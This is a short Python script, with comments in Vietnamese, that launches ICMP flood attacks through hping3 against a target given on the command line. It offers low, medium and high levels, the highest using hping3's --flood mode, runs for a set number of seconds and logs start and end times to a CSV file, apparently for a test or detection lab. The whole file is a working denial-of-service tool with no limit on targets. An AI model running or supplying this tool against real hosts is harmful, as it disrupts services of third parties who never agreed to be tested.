import subprocess
import time
import csv
import os
import shutil

# ms giua cac goi, cang nho cang manh. 'high' dung che do --flood cua hping3.
LEVELS = {'low': 100, 'medium': 20, 'high': 2}


def run_flood(target, level, duration, size=64, events_csv='events.csv'):
    if level not in LEVELS:
        raise ValueError(f"level khong hop le: {level}")

    # hping3 can quyen root va phai co san tren host chay flood.
    if shutil.which('hping3') is None:
        raise RuntimeError("Khong tim thay hping3 (cai: sudo apt install hping3)")

    interval_ms = LEVELS[level]

    # Lenh co ban: ICMP, kich thuoc goi = size byte.
    cmd = ['hping3', '--icmp', '-d', str(size)]

    if level == 'high':
        # --flood: gui nhanh nhat co the, KHONG kem -i.
        cmd.append('--flood')
    else:
        # -i uX: cho X micro-giay giua 2 goi.
        cmd += ['-i', f'u{interval_ms * 1000}']

    cmd.append(target)

    start_ts = time.time()
    log_event(events_csv, 'flood_start', target, level, start_ts)

    # Bo stdout/stderr cua hping3 de khong lam day terminal.
    proc = subprocess.Popen(
        cmd,
        stdout=subprocess.DEVNULL,
        stderr=subprocess.DEVNULL
    )

    try:
        time.sleep(duration)
    finally:
        proc.terminate()
        try:
            proc.wait(timeout=3)
        except subprocess.TimeoutExpired:
            proc.kill()
            proc.wait()

    end_ts = time.time()
    log_event(events_csv, 'flood_end', target, level, end_ts)


def log_event(path, event_type, target, level, ts):
    new_file = not os.path.exists(path)

    with open(path, 'a', newline='') as f:
        writer = csv.writer(f)

        if new_file:
            writer.writerow(['ts', 'event_type', 'target', 'level'])

        writer.writerow([ts, event_type, target, level])


if __name__ == '__main__':
    import sys

    if len(sys.argv) < 4:
        print("Dung: sudo python3 flood.py <target> <low|medium|high> <duration_giay>")
        sys.exit(1)

    run_flood(sys.argv[1], sys.argv[2], float(sys.argv[3]))
